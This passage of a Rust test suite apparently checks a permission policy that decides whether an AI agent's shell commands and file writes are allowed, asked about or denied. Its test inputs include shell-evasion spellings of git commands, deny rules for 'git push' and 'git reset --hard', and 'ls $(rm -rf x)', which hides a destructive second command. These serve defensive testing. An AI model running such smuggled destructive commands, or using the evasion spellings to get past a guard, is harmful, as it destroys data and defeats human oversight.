            Severity::Hard,
            ConstraintDecision::Deny,
            &[],
            &["git commit"],
        )]);
        let denied = rules.explain(&Access::command("git commit -m x"));
        assert!(matches!(denied.decision, Decision::Deny(_)));
        assert_eq!(
            denied.via,
            Via::Constraint {
                id: "C1".to_owned()
            }
        );
    }

    #[test]
    fn an_unsandboxed_shell_needs_approval() {
        let fixture = fixture();
        assert_eq!(
            policy(&fixture, Mode::WorkspaceWrite, true).decide(&Access::command("ls")),
            Decision::Allow
        );
        assert!(matches!(
            policy(&fixture, Mode::WorkspaceWrite, false).decide(&Access::command("ls")),
            Decision::Ask(reason) if reason.contains("not sandboxed")
        ));
        assert_eq!(
            policy(&fixture, Mode::Unrestricted, false).decide(&Access::command("ls")),
            Decision::Allow
        );
    }

    fn constraint(
        id: &str,
        severity: Severity,
        decision: ConstraintDecision,
        paths: &[&str],
        commands: &[&str],
    ) -> ConstraintRule {
        ConstraintRule {
            id: id.to_owned(),
            text: format!("constraint {id} holds"),
            severity,
            decision,
            paths: paths.iter().map(|path| (*path).to_owned()).collect(),
            commands: commands
                .iter()
                .map(|command| (*command).to_owned())
                .collect(),
        }
    }

    #[test]
    fn globs_match_segments_and_file_names() {
        let path = Path::new("/ws/sub/dir/package-lock.json");
        for pattern in [
            "package-lock.json",
            "/ws/sub/dir/package-lock.json",
            "/ws/*/dir/package-lock.json",
            "/ws/**",
            "**/package-lock.json",
            "**/dir/*.json",
            "*.json",
        ] {
            assert!(matches(pattern, path), "{pattern}");
        }
        for pattern in [
            "",
            "package-lock.yaml",
            "/ws/sub/dir",
            "/ws/*/package-lock.json",
            "lock.json",
            "dir/package-lock.json",
        ] {
            assert!(!matches(pattern, path), "{pattern}");
        }
        assert!(matches("/ws/**/*.rs", Path::new("/ws/a/b/c.rs")));
        assert!(matches("/ws/a/*", Path::new("/ws/a/x.rs")));
        assert!(!matches("/ws/a/*", Path::new("/ws/a/b/x.rs")));
        assert!(matches("/ws/**", Path::new("/ws")));
    }

    #[test]
    fn command_constraints_see_through_ordinary_shell_spellings() {
        for command in [
            "git -C . commit -m x",
            "git --no-pager commit",
            "git -c user.name=x commit",
            "/usr/bin/git commit -m x",
            "git co''mmit",
            "g\\it commit",
            "\"git\" commit",
        ] {
            assert!(command_matches("git commit", command), "{command}");
        }
        for command in ["git commits", "git -C . status", "legit commit", "git log"] {
            assert!(!command_matches("git commit", command), "{command}");
        }
    }

    #[test]
    fn commands_match_whole_words_anywhere() {
        for command in [
            "git commit",
            "  git commit  ",
            "git commit -m x",
            "git stash && git commit",
            "git commit\t--amend",
            // The shell splits these into commands though no space separates the words.
            "true;git commit -m x",
            "echo $(git commit)",
            "(git commit)",
            "x&&git commit",
            "cat f|git commit",
            "bash -c \"git commit\"",
            "`git commit`",
        ] {
            assert!(command_matches("git commit", command), "{command}");
        }
        for command in ["git commits", "legit commit", "git  commitx", "git"] {
            assert!(!command_matches("git commit", command), "{command}");
        }
        assert!(command_matches("git push", "git push origin main"));
        assert!(command_matches("push", "git push"));
        assert!(!command_matches("", "git push"));
    }

    #[test]
    fn empty_constraints_leave_decisions_alone() {
        let fixture = fixture();
        for mode in [Mode::ReadOnly, Mode::WorkspaceWrite, Mode::Unrestricted] {
            for sandboxed in [true, false] {
                let plain = policy(&fixture, mode, sandboxed);
                let with_empty = policy(&fixture, mode, sandboxed).with_constraints(Vec::new());
                assert_eq!(with_empty.constraints(), []);
                for access in [
                    Access::write(at(&fixture, "src/main.rs")),
                    Access::write(fixture.outside.join("x")),
                    Access::read(at(&fixture, "notes.md")),
                    Access::command("git commit -m x"),
                    Access::external("the github server's create_issue", false),
                ] {
                    assert_eq!(
                        plain.decide(&access),
                        with_empty.decide(&access),
                        "{mode:?} sandboxed={sandboxed}"
                    );
                }
            }
        }
    }

    #[test]
    fn a_deny_constraint_denies_an_allowed_write() {
        let fixture = fixture();
        let rules =
            policy(&fixture, Mode::WorkspaceWrite, true).with_constraints(vec![constraint(
                "C1",
                Severity::Hard,
                ConstraintDecision::Deny,
                &["package-lock.json"],
                &[],
            )]);
        assert_eq!(
            rules.decide(&Access::write(at(&fixture, "sub/package-lock.json"))),
            Decision::Deny("constraint C1 holds (constraint C1)".to_owned())
        );
        assert_eq!(
            rules.decide(&Access::write(at(&fixture, "src/main.rs"))),
            Decision::Allow
        );
    }

    #[test]
    fn an_ask_constraint_asks_about_an_allowed_write() {
        let fixture = fixture();
        let rules =
            policy(&fixture, Mode::WorkspaceWrite, true).with_constraints(vec![constraint(
                "C2",
                Severity::Soft,
                ConstraintDecision::Ask,
                &["src/**", "*.rs"],
                &[],
            )]);
        for path in ["src/main.rs", "lib.rs"] {
            assert!(
                matches!(
                    rules.decide(&Access::write(at(&fixture, path))),
                    Decision::Ask(reason) if reason.contains("constraint C2")
                ),
                "{path}"
            );
        }
        assert_eq!(
            rules.decide(&Access::write(at(&fixture, "notes.md"))),
            Decision::Allow
        );
    }

    #[test]
    fn a_relative_path_constraint_is_relative_to_the_workspace() {
        let fixture = fixture();
        let rules =
            policy(&fixture, Mode::WorkspaceWrite, true).with_constraints(vec![constraint(
                "C9",
                Severity::Hard,
                ConstraintDecision::Deny,
                &["docs/**", "src/*.rs"],
                &[],
            )]);
        for path in ["docs/a.md", "docs/deep/b.md", "src/main.rs"] {
            assert!(
                matches!(rules.decide(&Access::write(at(&fixture, path))), Decision::Deny(reason) if reason.contains("constraint C9")),
                "{path}"
            );
        }
        // Beyond the pattern: another directory, and a deeper one than `src/*.rs` names.
        for path in ["notes.md", "other/docs/a.md", "src/deep/main.rs"] {
            assert_eq!(
                rules.decide(&Access::write(at(&fixture, path))),
                Decision::Allow,
                "{path}"
            );
        }
    }

    #[test]
    fn a_path_constraint_holds_for_what_the_shell_writes() {
        let fixture = fixture();
        let rules =
            policy(&fixture, Mode::WorkspaceWrite, true).with_constraints(vec![constraint(
                "C8",
                Severity::Hard,
                ConstraintDecision::Deny,
                &["package-lock.json", "docs/**"],
                &[],
            )]);
        for command in [
            "echo '{}' > package-lock.json",
            "tee docs/a.md < notes",
            "sed -i s/a/b/ docs/guide.md",
            "rm package-lock.json",
            "dd if=x of=docs/b.md",
        ] {
            assert!(
                matches!(rules.decide(&Access::command(command)), Decision::Deny(reason) if reason.contains("constraint C8")),
                "{command}"
            );
        }
        // Reading them, or writing elsewhere, is not held up.
        for command in [
            "cat package-lock.json",
            "grep x docs/a.md",
            "echo hi > notes.txt",
        ] {
            assert_eq!(
                rules.decide(&Access::command(command)),
                Decision::Allow,
                "{command}"
            );
        }
    }

    #[test]
    fn command_constraints_deny_commits_and_pushes() {
        let fixture = fixture();
        let rules =
            policy(&fixture, Mode::WorkspaceWrite, true).with_constraints(vec![constraint(
                "C3",
                Severity::Hard,
                ConstraintDecision::Deny,
                &[],
                &["git commit", "git push"],
            )]);
        for command in ["git commit -m x", "npm test && git push", "git push"] {
            assert!(
                matches!(rules.decide(&Access::command(command)), Decision::Deny(reason) if reason.contains("constraint C3")),
                "{command}"
            );
        }
        assert_eq!(
            rules.decide(&Access::command("cargo test")),
            Decision::Allow
        );
    }

    #[test]
    fn a_path_constraint_ignores_reads() {
        let fixture = fixture();
        let rules =
            policy(&fixture, Mode::WorkspaceWrite, true).with_constraints(vec![constraint(
                "C1",
                Severity::Hard,
                ConstraintDecision::Deny,
                &["package-lock.json"],
                &[],
            )]);
        assert_eq!(
            rules.decide(&Access::read(at(&fixture, "package-lock.json"))),
            Decision::Allow,
            "a constraint is about actions, not reads"
        );
        assert!(matches!(
            rules.decide(&Access::write(at(&fixture, "package-lock.json"))),
            Decision::Deny(_)
        ));
    }

    #[test]
    fn constraints_only_tighten() {
        let fixture = fixture();
        // A deny from the mode stays a deny even when a soft constraint also matches.
        let read_only = policy(&fixture, Mode::ReadOnly, true).with_constraints(vec![constraint(
            "C2",
            Severity::Soft,
            ConstraintDecision::Ask,
            &["**"],
            &["git"],
        )]);
        assert!(matches!(
            read_only.decide(&Access::write(at(&fixture, "a.rs"))),
            Decision::Deny(reason) if reason.contains("read-only")
        ));
        // An ask from the mode becomes a deny when a deny constraint matches.
        let ask_then_deny =
            policy(&fixture, Mode::WorkspaceWrite, true).with_constraints(vec![constraint(
                "C1",
                Severity::Hard,
                ConstraintDecision::Deny,
                &["**"],
                &[],
            )]);
        assert!(matches!(
            ask_then_deny.decide(&Access::write(fixture.outside.join("x"))),
            Decision::Deny(reason) if reason.contains("constraint C1")
        ));
        // An ask from the mode stays an ask, with its own reason, when only soft asks match.
        let ask_stays_ask =
            policy(&fixture, Mode::WorkspaceWrite, true).with_constraints(vec![constraint(
                "C2",
                Severity::Soft,
                ConstraintDecision::Ask,
                &["**"],
                &[],
            )]);
        assert!(
            matches!(
                ask_stays_ask.decide(&Access::write(fixture.outside.join("x"))),
                Decision::Ask(reason) if reason.contains("outside the workspace")
            ),
            "the mode's reason is kept"
        );
        // No constraint can allow anything the mode would ask about or deny.
        let compare = |rules: &Policy, access: &Access| rules.decide(access);
        let permissive =
            policy(&fixture, Mode::WorkspaceWrite, false).with_constraints(vec![constraint(
                "C2",
                Severity::Soft,
                ConstraintDecision::Ask,
                &[],
                &[],
            )]);
        let plain = policy(&fixture, Mode::WorkspaceWrite, false);
        for access in [
            Access::write(fixture.outside.join("x")),
            Access::read(fixture.outside.join("x")),
            Access::command("git push"),
            Access::external("the github server's create_issue", false),
        ] {
            assert_ne!(compare(&permissive, &access), Decision::Allow, "{access:?}");
            assert_eq!(
                compare(&permissive, &access),
                compare(&plain, &access),
                "{access:?}"
            );
        }
    }

    #[test]
    fn any_deny_constraint_wins_over_an_ask_constraint() {
        let fixture = fixture();
        let rules = policy(&fixture, Mode::WorkspaceWrite, true).with_constraints(vec![
            constraint("C2", Severity::Soft, ConstraintDecision::Ask, &["**"], &[]),
            constraint(
                "C1",
                Severity::Hard,
                ConstraintDecision::Deny,
                &["*.lock"],
                &[],
            ),
        ]);
        assert!(matches!(
            rules.decide(&Access::write(at(&fixture, "Cargo.lock"))),
            Decision::Deny(reason) if reason.contains("C1")
        ));
        assert!(matches!(
            rules.decide(&Access::write(at(&fixture, "src/main.rs"))),
            Decision::Ask(reason) if reason.contains("C2")
        ));
    }

    #[test]
    fn a_prefix_rule_covers_longer_commands_at_a_word_boundary_and_a_command_rule_never_does() {
        let rule = |kind: &str, prefix: &str| Rule {
            key: format!("{kind}:{prefix}"),
            label: format!("`{prefix} …` commands"),
        };
        let cargo = rule("prefix", "cargo");
        assert!(
            cargo.covers(&rule("command", "cargo test")),
            "cargo covers cargo test"
        );
        assert!(cargo.covers(&rule("command", "cargo")), "and cargo");
        assert!(
            cargo.covers(&rule("prefix", "cargo test")),
            "and a narrower prefix"
        );
        assert!(
            !cargo.covers(&rule("command", "cargonaut")),
            "a word boundary, not a string prefix"
        );
        assert!(!cargo.covers(&rule("command", "git push")));
        assert!(
            !rule("prefix", "cargo test").covers(&cargo),
            "a narrower one does not cover the wider"
        );
        assert!(
            !rule("prefix", "").covers(&rule("command", "cargo")),
            "an empty prefix covers nothing"
        );

        // The exact rule never widens: `git --no-pager log` comes to `command:git`, and allowing
        // that for the session must leave `git push` asking.
        let bare = rule("command", "git");
        assert!(!bare.covers(&rule("command", "git push")));
        assert!(!bare.covers(&rule("prefix", "git push")));
        assert!(bare.covers(&bare), "itself, as it always did");

        // Allowing the wide one drops the narrow one it makes redundant.
        let dir = tempfile::tempdir().expect("directory");
        let policy = Policy::new(Mode::WorkspaceWrite, dir.path(), false).expect("policy");
        policy.allow_for_session(rule("command", "cargo test"));
        policy.allow_for_session(cargo.clone());
        assert_eq!(policy.session_rules(), [cargo]);
    }

    #[test]
    fn a_restricted_copy_is_stricter_than_the_policy_it_came_from_and_only_it() {
        let dir = tempfile::tempdir().expect("directory");
        let policy = Policy::new(Mode::Unrestricted, dir.path(), false).expect("policy");
        let rule = ConstraintRule {
            id: "agent:reviewer".to_owned(),
            text: "the reviewer agent may not push".to_owned(),
            severity: Severity::Hard,
            decision: ConstraintDecision::Deny,
            paths: vec!["**/migrations/**".to_owned()],
            commands: vec!["git push".to_owned()],
        };
        let strict = policy.restricted(vec![rule]);
        let push = Access::command("git push origin main");
        assert!(
            matches!(strict.decide(&push), Decision::Deny(reason) if reason.contains("agent:reviewer")),
            "the restricted copy denies it"
        );
        assert!(
            !matches!(policy.decide(&push), Decision::Deny(_)),
            "the policy it came from is not held to it"
        );
        assert!(matches!(
            strict.decide(&Access::command("git status")),
            Decision::Allow
        ));
        // A clone of the restricted copy keeps the restriction; the shared constraints still apply.
        let policy = policy.with_constraints(vec![ConstraintRule {
            id: "C1".to_owned(),
            text: "no force".to_owned(),
            severity: Severity::Hard,
            decision: ConstraintDecision::Deny,
            paths: Vec::new(),
            commands: vec!["git reset --hard".to_owned()],
        }]);
        let twice = policy.restricted(strict.effective_constraints());
        assert!(matches!(
            twice.decide(&Access::command("git reset --hard")),
            Decision::Deny(_)
        ));
        assert_eq!(twice.effective_constraints().len(), 3);
    }

    #[test]
    fn a_widened_prefix_allows_its_commands_and_a_bare_program_rule_allows_no_others() {
        let dir = tempfile::tempdir().expect("directory");
        let policy = Policy::new(Mode::WorkspaceWrite, dir.path(), false).expect("policy");
        let asks = |policy: &Policy, command: &str| {
            matches!(policy.decide(&Access::command(command)), Decision::Ask(_))
        };
        assert!(asks(&policy, "cargo test"), "unsandboxed commands ask");

        // `git --no-pager log` is the rule `command:git`: allowing it allows that, and no more.
        let rule = policy
            .rule(&Access::command("git --no-pager log"))
            .expect("a rule");
        assert_eq!(rule.key, "command:git");
        policy.allow_for_session(rule);
        assert!(!asks(&policy, "git --no-pager log"));
        assert!(
            asks(&policy, "git push --force"),
            "the program alone is not every command"
        );

        // The operator writing `cargo` for `cargo test` is the one way to widen.
        policy.allow_for_session(Rule {
            key: "prefix:cargo".to_owned(),
            label: "any `cargo` command".to_owned(),
        });
        assert!(!asks(&policy, "cargo test -p x"));
        assert!(!asks(&policy, "cargo build"));
        assert!(asks(&policy, "cargonaut run"), "a word boundary");
        assert!(asks(&policy, "git push --force"));
        assert!(
            asks(&policy, "cargo test && git push"),
            "a chain has no rule to be covered by"
        );
    }

    fn listed(fixture: &Fixture, mode: Mode) -> Policy {
        policy(fixture, mode, true).with_allowlist(Allowlist::new(&["git status", "ls", "cargo *"]))
    }

    #[test]
    fn a_command_off_the_allowlist_is_asked_about_in_every_mode() {
        let fixture = fixture();
        for mode in [Mode::ReadOnly, Mode::WorkspaceWrite, Mode::Unrestricted] {
            let rules = listed(&fixture, mode);
            assert_eq!(
                rules.decide(&Access::command("git status")),
                Decision::Allow,
                "{mode:?}"
            );
            let verdict = rules.explain(&Access::command("git push"));
            assert!(
                matches!(&verdict.decision, Decision::Ask(why) if why.starts_with(ALLOWLIST_REASON)),
                "{mode:?}: {verdict:?}"
            );
            assert_eq!(verdict.via, Via::Allowlist);
            // A chain is off the list if any one command in it is.
            assert!(matches!(
                rules.decide(&Access::command("git status && git push")),
                Decision::Ask(_)
            ));
            assert!(matches!(
                rules.decide(&Access::command("ls $(rm -rf x)")),
                Decision::Ask(_)
            ));
        }
    }

    #[test]
    fn without_an_allowlist_nothing_changes() {
        let fixture = fixture();
        let rules = policy(&fixture, Mode::Unrestricted, true);
        let verdict = rules.explain(&Access::command("git push"));
        assert_eq!(verdict.decision, Decision::Allow);
        assert_eq!(verdict.via, Via::Open);
    }

    #[test]
    fn an_allowed_rule_answers_an_allowlist_ask() {
        let fixture = fixture();
        let rules = listed(&fixture, Mode::Unrestricted);
        rules.allow_for_session(Rule {
            key: "prefix:git push".to_owned(),
            label: "`git push …` commands".to_owned(),
        });
        let verdict = rules.explain(&Access::command("git push origin main"));
        assert_eq!(verdict.decision, Decision::Allow);
        assert!(matches!(verdict.via, Via::Allowed { saved: false, .. }));
    }

    #[test]
    fn the_allowlist_does_not_loosen_a_deny_or_a_constraint() {
        let fixture = fixture();
        // A write outside a read-only session stays the mode's deny; the allowlist only adds asks.
        let rules = listed(&fixture, Mode::ReadOnly);
        let access = Access {
            command: Some("ls".to_owned()),
            writes: vec![at(&fixture, "x.txt")],
            ..Access::default()
        };
        assert!(matches!(rules.decide(&access), Decision::Deny(_)));
    }
}
